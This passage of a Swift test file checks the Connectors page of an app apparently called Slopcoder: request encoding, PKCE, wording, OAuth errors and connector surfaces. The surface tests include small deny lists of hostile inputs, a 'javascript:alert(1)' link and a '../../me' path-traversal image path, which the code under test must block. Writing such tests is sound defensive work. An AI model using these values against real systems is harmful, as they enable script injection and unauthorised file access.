import Foundation
import Testing
@testable import SlopcoderCore

// The Connectors page (phase 6, docs/connectors-page.md in the slopcoder
// repo): the wire against the server's fixtures, the words, the phone sign-in
// hand-off, the fallback to an older server, and the stub.

private func connectorFixture(_ name: String) throws -> JSONValue {
    try #require(JSONValue.parse(String(decoding: fixture("connectors/\(name).json"), as: UTF8.self)))
}

/// A request as the server reads it: a null member is the same as a missing
/// one, and so is a `clearSecret` that is false (the record's default).
private func withoutNulls(_ value: JSONValue) -> JSONValue {
    switch value {
    case .object(let object):
        return .object(JSONObject(object.entries.filter { $0.value != .null && !($0.key == "clearSecret" && $0.value == false) }
            .map { ($0.key, withoutNulls($0.value)) }))
    case .array(let items):
        return .array(items.map(withoutNulls))
    default:
        return value
    }
}

private func encoded<T: Encodable>(_ value: T) throws -> JSONValue {
    try #require(JSONValue.parse(String(decoding: Wire.encode(value), as: UTF8.self)))
}

private func stubSeam(_ server: StubServer) -> Seam {
    Seam(baseUrl: StubMode.credential.server, apiKey: StubMode.credential.apiKey, transport: server)
}

private let docsId = "019ad100-0000-7000-8000-000000000008"
private let gitlabId = "019ad100-0000-7000-8000-000000000002"
private let forgejoId = "019ad100-0000-7000-8000-000000000003"
private let plainGitId = "019ad100-0000-7000-8000-000000000004"
private let telegramId = "019ad100-0000-7000-8000-000000000005"
private let ntfyId = "019ad100-0000-7000-8000-000000000006"
private let githubId = "019ad100-0000-7000-8000-000000000001"
private let fixtureVerifier = "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"
private let fixtureChallenge = "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"

// MARK: - the wire

@Suite struct ConnectorWireTests {
    @Test func decodesTheListAndItsStates() throws {
        let list = try connectorFixture("list")["connectors"].arrayValue.map { try #require($0.decoded(ConnectorSummary.self)) }
        #expect(list.count == 10)
        let gitlab = try #require(list.first { $0.id == gitlabId })
        #expect(gitlab.family == .git && gitlab.legacyKind == 3)
        #expect(gitlab.health.state == .needsSignIn && gitlab.health.severity == .error)
        #expect(gitlab.attention.first?.action == .reconnect)
        let docs = try #require(list.first { $0.id == docsId })
        #expect(docs.toolNamespace == "docs")
        #expect(docs.attention.map(\.kind) == [.newTools, .routineBlocked])
        #expect(docs.attention[1].routineId == "019ad100-0000-7000-8000-000000000040")
        #expect(list.allSatisfy { $0.health.state.isKnown && $0.credential.isKnown && $0.family.isKnown })
        #expect(list.allSatisfy { $0.capabilities.allSatisfy { $0.key.isKnown } })
        let email = try #require(list.first { $0.definitionKey == "email" })
        #expect(!email.enabled && email.health.state == .off)
    }

    /// Channel and git kinds share numbers: `legacyKind` is read with `family`.
    @Test func legacyKindIsReadWithItsFamily() throws {
        let list = try connectorFixture("list")["connectors"].arrayValue.map { try #require($0.decoded(ConnectorSummary.self)) }
        let telegram = try #require(list.first { $0.id == telegramId })
        let github = try #require(list.first { $0.id == githubId })
        #expect(telegram.legacyKind == github.legacyKind)
        #expect(ConnectorWords.channelKind(telegram) == .telegram && ConnectorWords.gitKind(telegram) == nil)
        #expect(ConnectorWords.gitKind(github) == .gitHub && ConnectorWords.channelKind(github) == nil)
    }

    @Test func decodesTheDirectory() throws {
        let entries = try connectorFixture("directory")["directory"].arrayValue.map { try #require($0.decoded(ConnectorDirectoryEntry.self)) }
        #expect(entries.count == 12)
        let forgejo = try #require(entries.first { $0.key == "forgejo" })
        #expect(forgejo.signIn.methods.first?.method == .oAuth && forgejo.signIn.methods.first?.available == false)
        #expect(forgejo.signIn.methods.first?.unavailable?.contains("paste a token instead") == true)
        let published = try #require(entries.first { $0.publishedId != nil })
        #expect(published.label == "Company docs" && published.signIn.instance == .fixed)
        let github = try #require(entries.first { $0.key == "github" })
        #expect(github.signIn.instances.first?.clientRegistrationId == "019ad100-0000-7000-8000-000000000030")
        // Two entries share the key "mcp": the id tells them apart.
        #expect(Set(entries.map(\.id)).count == entries.count)
    }

    @Test func decodesEveryDetail() throws {
        let mcp = try #require(try connectorFixture("detail-mcp")["detail"].decoded(ConnectorDetail.self))
        #expect(mcp.tools.count == 11)
        #expect(mcp.tools.first { $0.name == "legacy_sync" }?.removed == true)
        #expect(mcp.tools.first { $0.name == "summarize_page" }?.new == true)
        #expect(mcp.prompts.map(\.command) == ["/docs:summarize", "/docs:weekly-digest"])
        #expect(mcp.prompts[0].arguments.map(\.name) == ["page", "audience"])
        #expect(mcp.settings.mcp?.transport == .http && mcp.settings.mcp?.showSurfaces == true)
        #expect(mcp.resourceCount == 12)
        #expect(mcp.tools.allSatisfy { $0.kind.isKnown && $0.permission.isKnown && $0.behaviour.isKnown && $0.permissionScope.isKnown })

        let git = try #require(try connectorFixture("detail-git")["detail"].decoded(ConnectorDetail.self))
        #expect(git.tools.allSatisfy { $0.kindSource == .builtin && $0.permissionScope == .global })
        #expect(git.settings.git?.repoLinks == 1 && git.settings.git?.forgeCapabilities.isEmpty == false)

        let channel = try #require(try connectorFixture("detail-channel")["detail"].decoded(ConnectorDetail.self))
        #expect(channel.settings.channel?.pairedPeers.isEmpty == false)
        #expect(channel.settings.channel?.pendingPairings.isEmpty == false)
    }

    /// Each request the fixtures show is what the app sends (a null member being a missing one).
    @Test func encodesTheRequestsAsTheFixturesShow() throws {
        let mcp = try connectorFixture("detail-mcp")
        #expect(try encoded(UpdateConnectorToolRequest(permission: .ask)) == withoutNulls(mcp["setTool"]))
        #expect(try encoded(UpdateConnectorToolRequest(kind: .read)) == withoutNulls(mcp["confirmRead"]))
        #expect(try encoded(UpdateConnectorToolRequest(kind: .server, onByDefault: true)) == withoutNulls(mcp["backToServerKind"]))
        #expect(try encoded(ApplyConnectorPresetRequest(preset: .allowReadsAskChanges)) == withoutNulls(mcp["preset"]))
        #expect(try encoded(PatchConnectorRequest(showSurfaces: false)) == withoutNulls(mcp["patch"]))
        let create = try #require(mcp["create"].decoded(CreateConnectorRequest.self))
        #expect(try encoded(create) == withoutNulls(mcp["create"]))
        #expect(try encoded(UpdateConnectorRequest(mcp: McpConnectorDraft(removeSecrets: ["X-Api-Key"]))) == withoutNulls(mcp["removeSecret"]))
        #expect(mcp["createNeedsSignIn"].decoded(CreateConnectorResult.self)?.signInRequired == true)
        #expect(mcp["test"].decoded(ConnectorTestResult.self)?.toolCount == 10)

        let git = try connectorFixture("detail-git")
        let token = CreateConnectorRequest(
            definitionKey: "git", instance: "https://code.example.org/team/", token: "<the token>", username: "deploy"
        )
        #expect(try encoded(token) == withoutNulls(git["createWithToken"]))
        #expect(git["refused"].decoded(CreateConnectorResult.self)?.error == "That token was refused by code.example.org (401).")
        #expect(git["created"].decoded(CreateConnectorResult.self)?.id == plainGitId)

        let channel = try connectorFixture("detail-channel")
        let update = UpdateConnectorRequest(displayName: "Assistant", channel: ChannelConnectorDraft(settings: #"{"allowGroups":true}"#))
        #expect(try encoded(update) == withoutNulls(channel["update"]))
        #expect(channel["pairRefused"].decoded(ConnectorWriteResult.self)?.error == "That code is not pending on this bot.")
        #expect(try encoded(UpdateConnectorRequest(channel: ChannelConnectorDraft(clearSecret: true))) == withoutNulls(channel["clearSecret"]))
        // A chat channel lends send_message (phase 7), so it has a session switch.
        #expect(channel["detail"].decoded(ConnectorDetail.self)?.connector.sessionSwitch == .tools)

        let session = try connectorFixture("session")
        #expect(try encoded(UpdateSessionConnectorRequest(on: false)) == withoutNulls(session["turnOff"]))
        #expect(try encoded(UpdateSessionConnectorRequest(toolsOff: ["purge_space"])) == withoutNulls(session["toolsOff"]))
        // An empty list is every tool on, not "unchanged": it is sent.
        #expect(try encoded(UpdateSessionConnectorRequest(toolsOff: [])) == withoutNulls(session["everyToolOn"]))
        let choices = session["createChoice"].arrayValue.compactMap { $0.decoded(SessionConnectorChoice.self) }
        #expect(try encoded(choices) == withoutNulls(session["createChoice"]))
    }

    /// A clear goes alone: never with a value for the same field.
    @Test func clearsAreSentOnlyAlone() throws {
        #expect(try encoded(ChannelConnectorDraft(clearSecret: true)) == ["clearSecret": true])
        #expect(try encoded(ChannelConnectorDraft(secret: "s", clearSecret: true)) == ["secret": "s"])
        #expect(try encoded(ChannelConnectorDraft(settings: "{}")) == ["settings": "{}"])
        #expect(try encoded(McpConnectorDraft(removeSecrets: ["API_KEY"])) == ["removeSecrets": ["API_KEY"]])
        #expect(try encoded(McpConnectorDraft(secrets: ["A": "b"], removeSecrets: ["API_KEY"]))["removeSecrets"] == .null)
        #expect(try encoded(McpConnectorDraft(removeSecrets: [])) == [:])
    }

    @Test func secretsStayOutOfDescriptions() {
        let create = CreateConnectorRequest(
            definitionKey: "mcp", token: "tok-SECRET", appPassword: "pw-SECRET",
            channel: ChannelConnectorDraft(secret: "ch-SECRET"), mcp: McpConnectorDraft(secrets: ["API_KEY": "mcp-SECRET"])
        )
        let update = UpdateConnectorRequest(token: "tok-SECRET", appPassword: "pw-SECRET", channel: ChannelConnectorDraft(secret: "ch-SECRET"))
        let complete = CompleteConnectorOAuthRequest(flowId: "f", appVerifier: fixtureVerifier)
        for text in ["\(create)", "\(update)", "\(complete)", String(reflecting: complete)] {
            #expect(!text.contains("SECRET") && !text.contains(fixtureVerifier))
        }
    }

    @Test func decodesTheSignInAnswers() throws {
        let oauth = try connectorFixture("oauth")
        let app = try #require(oauth["startAppRequest"].decoded(StartConnectorOAuthRequest.self))
        #expect(app.channel == .app && app.appChallenge == fixtureChallenge)
        #expect(try encoded(app) == withoutNulls(oauth["startAppRequest"]))
        let reconnect = try #require(oauth["startReconnectRequest"].decoded(StartConnectorOAuthRequest.self))
        #expect(try encoded(reconnect) == withoutNulls(oauth["startReconnectRequest"]))
        #expect(try encoded(try #require(oauth["startWebRequest"].decoded(StartConnectorOAuthRequest.self))) == withoutNulls(oauth["startWebRequest"]))
        let complete = CompleteConnectorOAuthRequest(flowId: "019ad100-0000-7000-8000-000000000061", appVerifier: fixtureVerifier)
        #expect(try encoded(complete) == withoutNulls(oauth["completeRequest"]))

        let started = try #require(oauth["startApp"].decoded(StartConnectorOAuthResult.self))
        #expect(started.beginUrl?.contains("/connect/begin?ticket=") == true)
        for (key, code) in [("startUnsupported", "unsupported"), ("startNoClient", "noClient"), ("startInvalidTarget", "invalidTarget"),
                            ("startSignInNotRequired", "signInNotRequired")] {
            let answer = try #require(oauth[key].decoded(StartConnectorOAuthResult.self))
            #expect(answer.error?.rawValue == code && answer.error?.isKnown == true && answer.message?.isEmpty == false)
        }
        for (key, code) in [("completeVerifierMismatch", "verifierMismatch"), ("completeWrongUser", "wrongUser"), ("completeExpired", "expired"),
                            ("completeAlreadyCompleted", "alreadyCompleted"), ("completeUnknownFlow", "unknownFlow"),
                            ("completeAccountMismatch", "accountMismatch")] {
            #expect(oauth[key].decoded(CompleteConnectorOAuthResult.self)?.error?.rawValue == code)
        }
        #expect(oauth["completed"].decoded(CompleteConnectorOAuthResult.self)?.accountName == "@alice")
        for key in ["statusPending", "statusAwaitingApp", "statusDone", "statusDenied", "statusProviderError", "statusNetwork",
                    "statusTicketUsed", "statusStateMismatch"] {
            let status = try #require(oauth[key].decoded(ConnectorOAuthStatus.self))
            #expect(status.state.isKnown)
            #expect((status.state == .failed) == (status.error != nil))
        }
    }

    @Test func decodesSessionsRoutinesSlashAndAdmin() throws {
        let session = try #require(try connectorFixture("session")["connectors"].decoded(SessionConnectors.self))
        #expect(session.connectors.count == 3 && session.toolsOn == 20 && session.toolsWarnAbove == 40 && !session.legacy)
        #expect(session.connectors[1].toolsOff == ["purge_space", "old_lookup"] && session.connectors[1].toolsPending == ["summarize_page"])
        // An answer from before `sessionSwitch` means the contract's default.
        #expect(session.connectors.allSatisfy { $0.sessionSwitch == .tools })

        let routine = try connectorFixture("routine")
        let grants = routine["grants"].arrayValue.compactMap { $0.decoded(RoutineConnectorGrant.self) }
        #expect(grants.count == 2 && grants[0].grantedBy == .agent && grants[0].tools["create_page"] == .never)
        #expect(grants.allSatisfy { $0.tools.values.allSatisfy(\.isKnown) })
        let request = RoutineConnectorCheckRequest(grants: grants)
        #expect(try #require(routine["checkRequest"].decoded(RoutineConnectorCheckRequest.self)) == request)
        let check = try #require(routine["check"].decoded(RoutineConnectorCheck.self))
        #expect(!check.ready && check.connectors[0].unresolved.count == 5 && check.connectors[0].removed == ["legacy_sync"])
        #expect(routine["checkReady"].decoded(RoutineConnectorCheck.self)?.ready == true)

        let commands = try connectorFixture("slash")["commands"].arrayValue.compactMap { $0.decoded(SlashCommandInfo.self) }
        #expect(commands.count == 4)
        let summarize = try #require(commands.first { $0.name == "docs:summarize" })
        #expect(summarize.source?.connectorName == "Docs" && summarize.arguments?.first?.required == true)
        #expect(commands.first { $0.name == "help" }?.source == nil)

        // Admin pages stay on the web; the fixture still reads.
        let admin = try connectorFixture("admin")
        #expect(admin["clients"].arrayValue.isEmpty == false && admin["published"].arrayValue.isEmpty == false)
    }

    /// A routine decision this build doesn't know is kept, and sent back as it came.
    @Test func keepsADecisionItDoesNotKnow() throws {
        let grant = try #require(Wire.decode(RoutineConnectorGrant.self, from: #"{"connectorId":"c","tools":{"a":"later","b":"allow"}}"#))
        #expect(grant.tools["a"] == RoutineToolDecision(rawValue: "later") && grant.tools["a"]?.isKnown == false)
        #expect(ConnectorWords.decisionLabel(grant.tools["a"]) == "Not allowed")
        #expect(try encoded(grant)["tools"]["a"] == "later")
    }

    @Test func readsTheNewSurfaceOrigin() {
        let payload = JSONValue.parse(#"{"surfaceId":"mcp:docs:x","origin":{"connectorId":"c","connector":"Docs","tool":"digest"}}"#)!
        #expect(SurfaceOrigin.of(payload) == SurfaceOrigin(connectorId: "c", connector: "Docs", tool: "digest"))
        #expect(SurfaceOrigin.of(JSONValue.parse(#"{"surfaceId":"x"}"#)!) == nil)
        #expect(SurfaceOrigin.of(JSONValue.parse(#"{"surfaceId":"x","origin":null}"#)!) == nil)
    }

    /// The stub embeds the fixtures; they must be the copied files, byte for byte.
    @Test func theStubEmbedsTheFixturesUnchanged() throws {
        let names = ["admin", "detail-channel", "detail-git", "detail-mcp", "directory", "list", "oauth", "routine", "session", "slash"]
        #expect(Set(StubConnectorFixtures.files.keys) == Set(names))
        for name in names {
            #expect(Data((StubConnectorFixtures.files[name] ?? "").utf8) == (try fixture("connectors/\(name).json")), "\(name).json: run scripts/embed-connector-fixtures.py")
        }
    }
}

// MARK: - PKCE

@Suite struct PkceTests {
    private func hex(_ bytes: [UInt8]) -> String { bytes.map { String(format: "%02x", $0) }.joined() }

    @Test func hashesLikeSha256() {
        #expect(hex(Pkce.sha256([])) == "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855")
        #expect(hex(Pkce.sha256(Array("abc".utf8))) == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        #expect(hex(Pkce.sha256(Array("abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq".utf8)))
            == "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1")
        #expect(hex(Pkce.sha256(Array(repeating: UInt8(ascii: "a"), count: 1000)))
            == "41edece42d63e8d9bf515a9ba6932e1c20cbc9f5a5d134645adb5db1b9737ea3")
    }

    /// RFC 7636 appendix B, which the fixtures use too.
    @Test func makesTheChallengeOfTheFixtureVerifier() {
        #expect(Pkce.challenge(for: fixtureVerifier) == fixtureChallenge)
    }

    @Test func verifiersAreFreshAndUrlSafe() {
        let one = Pkce.makeVerifier(), two = Pkce.makeVerifier()
        #expect(one != two && one.count == 43)
        #expect(one.allSatisfy { $0.isLetter || $0.isNumber || $0 == "-" || $0 == "_" })
    }
}

// MARK: - words

@Suite struct ConnectorWordsTests {
    private func list() throws -> [ConnectorSummary] {
        try connectorFixture("list")["connectors"].arrayValue.map { try #require($0.decoded(ConnectorSummary.self)) }
    }

    @Test func needsAttentionListsTroubleErrorsFirstAndNeverInfo() throws {
        let rows = ConnectorWords.needsAttention(try list())
        #expect(rows.first?.item.severity == .error)
        #expect(rows.allSatisfy { $0.item.severity != .info })
        #expect(!rows.contains { $0.connector.id == plainGitId })
        #expect(rows.first { $0.connector.id == gitlabId }?.action == .reconnect)
        #expect(rows.first { $0.connector.id == ntfyId }?.action == .test)
        #expect(Set(rows.map(\.id)).count == rows.count)
        // The plain git connector's unverified secret is a quiet note with nothing to press.
        let plain = try #require(try list().first { $0.id == plainGitId })
        #expect(!ConnectorWords.notes(plain).isEmpty)
        #expect(plain.attention.allSatisfy { ConnectorWords.action($0) == nil })
    }

    @Test func anUnknownSeverityIsAWarningAndAnUnknownActionNoButton() {
        let odd = ConnectorAttention(kind: ConnectorAttentionKind(rawValue: "quota"), severity: ConnectorSeverity(rawValue: "loud"), message: "Over quota.",
                                     action: ConnectorAction(rawValue: "upgrade"))
        let connector = ConnectorSummary(id: "x", displayName: "X", attention: [odd])
        let rows = ConnectorWords.needsAttention([connector])
        #expect(rows.count == 1 && rows[0].action == nil)
        #expect(ConnectorWords.tone(odd.severity) == .warn)
        // Open routine without a routine has nothing to open.
        let blocked = ConnectorAttention(kind: .routineBlocked, severity: .warning, message: "m", action: .openRoutine)
        #expect(ConnectorWords.action(blocked) == nil)
    }

    @Test func healthLinesAndIcons() throws {
        let all = try list()
        let docs = try #require(all.first { $0.id == docsId })
        #expect(ConnectorWords.healthTone(docs.health) == .ok)
        #expect(ConnectorWords.healthLine(docs.health) == docs.health.message)
        let gitlab = try #require(all.first { $0.id == gitlabId })
        #expect(ConnectorWords.healthTone(gitlab.health) == .error && ConnectorWords.healthIcon(gitlab.health) == "circle-x")
        let odd = ConnectorHealth(state: ConnectorHealthState(rawValue: "melting"), severity: .warning, message: "")
        #expect(ConnectorWords.healthLine(odd).contains("melting"))
        for connector in all { #expect(KubaiIcons.contains(ConnectorWords.healthIcon(connector.health))) }
    }

    @Test func chipsSkipUnknownKeysAndMuteUnavailableOnes() throws {
        var docs = try #require(try list().first { $0.id == docsId })
        docs.capabilities.append(ConnectorCapabilityState(key: ConnectorCapabilityKey(rawValue: "telepathy")))
        let chips = ConnectorWords.chips(docs)
        #expect(!chips.contains { !$0.key.isKnown })
        #expect(chips.contains { $0.key == .content && !$0.available })
    }

    @Test func directoryIsGroupedLikeTheWeb() throws {
        let entries = try connectorFixture("directory")["directory"].arrayValue.compactMap { $0.decoded(ConnectorDirectoryEntry.self) }
        let groups = ConnectorWords.directoryGroups(entries.reversed())
        #expect(groups.map(\.title) == ["Built in", "Published by your admin", "Custom"])
        #expect(groups[0].entries.map(\.key) == ConnectorWords.builtinOrder)
        #expect(groups[1].entries.map(\.label) == ["Company docs"])
        #expect(groups[2].entries.first?.signIn.methods.map(\.method) == [.mcpUrl, .stdio])
        let azure = try #require(entries.first { $0.key == "azure-devops" })
        let oauth = try #require(azure.signIn.methods.first { $0.method == .oAuth })
        #expect(ConnectorWords.unavailable(oauth)?.isEmpty == false)
        #expect(ConnectorWords.methods(ConnectorDirectoryEntry(signIn: ConnectorSignIn(methods: [ConnectorSignInMethod(method: ConnectorSignInMethodKind(rawValue: "magic"))]))).isEmpty)
        #expect(ConnectorWords.directoryFooter.hasPrefix("Coming later"))
    }

    /// The token form is built from a directory entry.
    @Test func gitEntriesBecomeTokenFormDescriptors() throws {
        let entries = try connectorFixture("directory")["directory"].arrayValue.compactMap { $0.decoded(ConnectorDirectoryEntry.self) }
        let gitEntry = try #require(entries.first { $0.key == "git" })
        let plain = try #require(ConnectorWords.gitKind(gitEntry))
        #expect(plain.kind.rawValue == 5 && plain.instanceMode == .required && plain.usernameMode == .optional && plain.signsInWithToken)
        let tangledEntry = try #require(entries.first { $0.key == "tangled" })
        let tangled = try #require(ConnectorWords.gitKind(tangledEntry))
        #expect(tangled.methods.contains(.appPassword))
        let telegram = try #require(entries.first { $0.key == "telegram" })
        #expect(ConnectorWords.gitKind(telegram) == nil)
    }

    @Test func toolRowsSayKindPermissionAndBehaviour() throws {
        let tools = try #require(try connectorFixture("detail-mcp")["detail"].decoded(ConnectorDetail.self)).tools
        func tool(_ name: String) throws -> ConnectorTool { try #require(tools.first { $0.name == name }) }
        #expect(ConnectorWords.kindLabel(try tool("search_docs")) == "Reads (server says)")
        #expect(ConnectorWords.kindLabel(try tool("get_page")) == "Reads (you confirmed)")
        #expect(ConnectorWords.kindLabel(try tool("create_page")) == "Changes things (server says)")
        #expect(ConnectorWords.kindLabel(try tool("delete_page")) == "Changes things (you set)")
        #expect(ConnectorWords.behaviourLine(try tool("search_docs").behaviour) == "screened, not asked")
        #expect(ConnectorWords.behaviourLine(try tool("export_space").behaviour) == "a person decides, every time")
        #expect(ConnectorWords.permissionLabel(try tool("old_lookup").permission) == "Never")
        #expect(ConnectorWords.isReadOnly(try tool("legacy_sync")))
        #expect(ConnectorWords.orderedTools(tools).last?.name == "legacy_sync")
        #expect(ConnectorWords.newBadge(try tool("summarize_page"), in: .fixed("2026-12-03T00:00:00Z"))?.hasPrefix("new since") == true)
        #expect(ConnectorWords.newBadge(try tool("search_docs")) == nil)
        #expect(ConnectorWords.kindChoices(try tool("get_page")).map(\.kind) == [.read, .write, .server])
        #expect(ConnectorWords.kindChoices(try tool("search_docs")).map(\.kind) == [.read, .write])

        // A word this build doesn't know: "Other", and nothing to change.
        var odd = try tool("search_docs")
        odd.permission = ConnectorToolPermission(rawValue: "sometimes")
        #expect(ConnectorWords.permissionLabel(odd.permission) == "Other" && !ConnectorWords.canSetPermission(odd))
        var oddKind = try tool("search_docs")
        oddKind.kind = ConnectorToolKind(rawValue: "admin")
        #expect(ConnectorWords.kindLabel(oddKind) == "Other" && ConnectorWords.isReadOnly(oddKind))
        #expect(ConnectorWords.behaviourLine(ConnectorToolBehaviour(rawValue: "x")) == "Other")
    }

    @Test func builtInToolsChangeOnlyTheirPermissionEverywhere() throws {
        let tools = try #require(try connectorFixture("detail-git")["detail"].decoded(ConnectorDetail.self)).tools
        for tool in tools {
            #expect(!ConnectorWords.canSetKind(tool) && ConnectorWords.canSetPermission(tool))
            #expect(ConnectorWords.globalNote(tool)?.contains("every connector") == true)
            #expect(ConnectorWords.kindLabel(tool).hasSuffix("(built in)"))
        }
    }

    @Test func sessionNotesAndTheWarning() throws {
        var session = try #require(try connectorFixture("session")["connectors"].decoded(SessionConnectors.self))
        #expect(ConnectorWords.toolsWarning(session) == nil)
        #expect(ConnectorWords.needsRefresh(session))
        #expect(ConnectorWords.pendingNote.contains("Refresh tools"))
        session.toolsOn = 41
        #expect(ConnectorWords.toolsWarning(session)?.contains("41") == true)
        session.toolsOn = 40
        #expect(ConnectorWords.toolsWarning(session) == nil)
    }

    @Test func savingIsBlockedInTheServersWords() throws {
        let routine = try connectorFixture("routine")
        let check = try #require(routine["check"].decoded(RoutineConnectorCheck.self))
        // Every connector with undecided tools says so, GitLab's though it needs signing in.
        #expect(ConnectorWords.saveBlock(check) == "5 tools of Docs are undecided. 13 tools of GitLab are undecided.")
        #expect(ConnectorWords.saveBlock(routine["checkReady"].decoded(RoutineConnectorCheck.self)) == nil)
        // A problem with nothing undecided (needs reconnecting) doesn't block saving.
        var reconnect = check
        reconnect.connectors.removeFirst()
        #expect(ConnectorWords.saveBlock(reconnect) == "13 tools of GitLab are undecided.")
        reconnect.connectors[0].unresolved = []
        reconnect.connectors[0].problem = "GitLab needs reconnecting."
        #expect(ConnectorWords.saveBlock(reconnect) == nil)
        // Without the server's sentence, this build's.
        var bare = check
        bare.connectors[0].problem = nil
        #expect(ConnectorWords.saveBlock(bare) == "Decide 5 tools in Docs before saving. 13 tools of GitLab are undecided.")
    }

    @Test func slashCommandsSayTheirConnector() throws {
        let commands = try connectorFixture("slash")["commands"].arrayValue.compactMap { $0.decoded(SlashCommandInfo.self) }
        let summarize = try #require(commands.first { $0.name == "docs:summarize" })
        #expect(ConnectorWords.slashSource(summarize) == "from Docs")
        #expect(ConnectorWords.slashArguments(summarize) == "page audience?")
        #expect(ConnectorWords.slashSource(try #require(commands.first { $0.name == "help" })) == nil)
        #expect(matchCommands(commands, prefix: "docs").map(\.name).contains("docs:summarize"))
    }

    @Test func attributionSaysWhoseItIs() {
        let origin = SurfaceOrigin(connectorId: docsId, connector: "Docs", tool: "weekly_digest")
        #expect(ConnectorWords.attribution(origin) == "From Docs · weekly_digest — not the agent")
        #expect(ConnectorWords.attributionLabel(origin).contains("not by the agent"))
        // An origin missing its name or tool still says it isn't the agent's.
        #expect(ConnectorWords.attribution(SurfaceOrigin()) == "From a connector — not the agent")
        #expect(ConnectorWords.attribution(SurfaceOrigin(tool: "digest")) == "From a connector · digest — not the agent")
        #expect(ConnectorWords.attribution(SurfaceOrigin(connector: "Docs")) == "From Docs — not the agent")
        #expect(ConnectorWords.attributionLabel(SurfaceOrigin()) == "Shown by a connector, not by the agent")
        #expect(SurfaceOrigin.of(["origin": .object([:])]) != nil && SurfaceOrigin.of(["origin": "mcp:recipes/get_recipe"]) == nil)
    }

    @Test func everyOAuthErrorIsWordedForPeople() {
        #expect(ConnectorOAuthError.allKnown.count == 15)
        for code in ConnectorOAuthError.allKnown {
            let words = ConnectorWords.oAuthWords(code)
            #expect(!words.contains(code.rawValue) && words.hasSuffix("."))
            #expect(!ConnectorWords.oAuthTitle(code).isEmpty)
            #expect(ConnectorWords.oAuthMessage(code, nil) == words)
            #expect(ConnectorWords.oAuthMessage(code, "The server's own.") == "The server's own.")
        }
        #expect(ConnectorWords.oAuthWords(ConnectorOAuthError(rawValue: "solarFlare")).contains("solarFlare"))
        #expect(ConnectorWords.webFallback(server: "https://code.example/").contains("https://code.example/settings/connectors"))
    }
}

// MARK: - surfaces

@Suite @MainActor struct ConnectorSurfaceTests {
    @Test func aConnectorsSurfaceCarriesItsOriginAndOnlyTheBasicCatalog() throws {
        let book = SurfaceBook()
        _ = book.ingest(StubWorld.runningEvents)
        let folded = SurfaceItem(surfaceId: StubWorld.connectorSurfaceId, revision: 1)
        let item = book.item(StubWorld.connectorSurfaceId, folded: folded)
        #expect(item.origin == StubWorld.connectorOrigin)
        #expect(item.status == .ready && item.tree != nil)
        #expect(book.catalogs(for: StubWorld.connectorOrigin).map(\.id) == [A2UIBasicCatalog.catalog.id])
        #expect(book.catalogs(for: nil).count == book.catalogs.count)

        var folder = TranscriptFolder()
        let surface = try #require(folder.fold(StubWorld.runningEvents).compactMap(\.surface).first)
        #expect(surface.origin == StubWorld.connectorOrigin)
    }

    @Test func aConnectorsLinkGoesThroughTheHostPrompt() async throws {
        let book = SurfaceBook()
        let opened = Recorder<String>()
        book.openURL = { opened.add("agent:\($0.absoluteString)") }
        book.openConnectorURL = { url, origin in opened.add("\(origin.connector):\(url.absoluteString)") }
        _ = book.ingest(StubWorld.runningEvents)
        let tree = try #require(book.item(StubWorld.connectorSurfaceId, folded: SurfaceItem(surfaceId: StubWorld.connectorSurfaceId, revision: 1)).tree)
        let button = try #require(tree.nodes.values.first { $0.componentId == "open" })
        #expect(book.press(StubWorld.connectorSurfaceId, node: button.id) == nil)
        #expect(await settled { !opened.values.isEmpty })
        #expect(opened.values == ["Docs:\(StubWorld.connectorLink)"])
        #expect(SurfaceLinks.isAllowedFromConnector(URL(string: "https://docs.example.com/x")!))
        #expect(SurfaceLinks.isAllowedFromConnector(URL(string: "mailto:a@b.c")!))
        #expect(SurfaceLinks.host(URL(string: "mailto:a@b.c?subject=x")!) == "a@b.c")
        #expect(!SurfaceLinks.isAllowedFromConnector(URL(string: "/relative/page")!))
        #expect(!SurfaceLinks.isAllowedFromConnector(URL(string: "javascript:alert(1)")!))
        #expect(!SurfaceLinks.isAllowedFromConnector(URL(string: "slopcoder://settings/connectors")!))
        #expect(SurfaceLinks.host(URL(string: "https://Docs.Example.com/x")!) == "docs.example.com")
    }

    @Test func connectorImagesComeOnlyFromTheServersRoute() {
        let base = "https://code.example"
        let session = "019ad100-0000-7000-8000-0000000000aa"
        let kept = "/api/seam/sessions/\(session)/surface-images/0123456789abcdef0123456789abcdef"
        #expect(SurfaceMedia.connectorImage(kept, baseUrl: base, sessionId: session) == .load(MediaSource(uri: base + kept, authed: true)))
        // The session id is compared without regard to case, as a GUID.
        #expect(SurfaceMedia.connectorImage(kept, baseUrl: base, sessionId: session.uppercased()) != .blocked)
        // Another session's image is not this surface's, even a kept one or a placeholder.
        let other = "019ad100-0000-7000-8000-0000000000bb"
        #expect(SurfaceMedia.connectorImage(kept, baseUrl: base, sessionId: other) == .blocked)
        #expect(SurfaceMedia.connectorImage("/api/seam/sessions/\(other)/surface-images/p-Y2RuLmV4YW1wbGUuY29t", baseUrl: base, sessionId: session) == .blocked)
        // A surface whose session isn't known loads nothing.
        #expect(SurfaceMedia.connectorImage(kept, baseUrl: base, sessionId: nil) == .blocked)
        let host = Pkce.base64url(Data("cdn.example.com".utf8))
        #expect(SurfaceMedia.connectorImage("/api/seam/sessions/\(session)/surface-images/p-\(host)", baseUrl: base, sessionId: session) == .placeholder(host: "cdn.example.com"))
        for blocked in [
            "https://cdn.docs.example.com/charts/week.png", "data:image/png;base64,iVBORw0KGgo=", "/tool-images/abc",
            "\(base)\(kept)", "//code.example\(kept)", "/api/seam/sessions/not-a-guid/surface-images/abc",
            "/api/seam/sessions/\(session)/surface-images/", "/api/seam/sessions/\(session)/surface-images/a.b",
            "/api/seam/sessions/\(session)/surface-images/../../me", "/api/seam/sessions/\(session)/surface-images/x/y",
            "/api/seam/sessions/\(session)/surface-images/\(String(repeating: "a", count: 129))",
            "/api/seam/sessions/\(session)/surface-images/abc?x=1",
        ] {
            #expect(SurfaceMedia.connectorImage(blocked, baseUrl: base, sessionId: session) == .blocked, "\(blocked)")
        }
        #expect(SurfaceMedia.connectorImage(kept, baseUrl: nil, sessionId: session) == .blocked)
    }

    @Test func aPressOnAConnectorsSurfaceIsRecordedWithItsOrigin() throws {
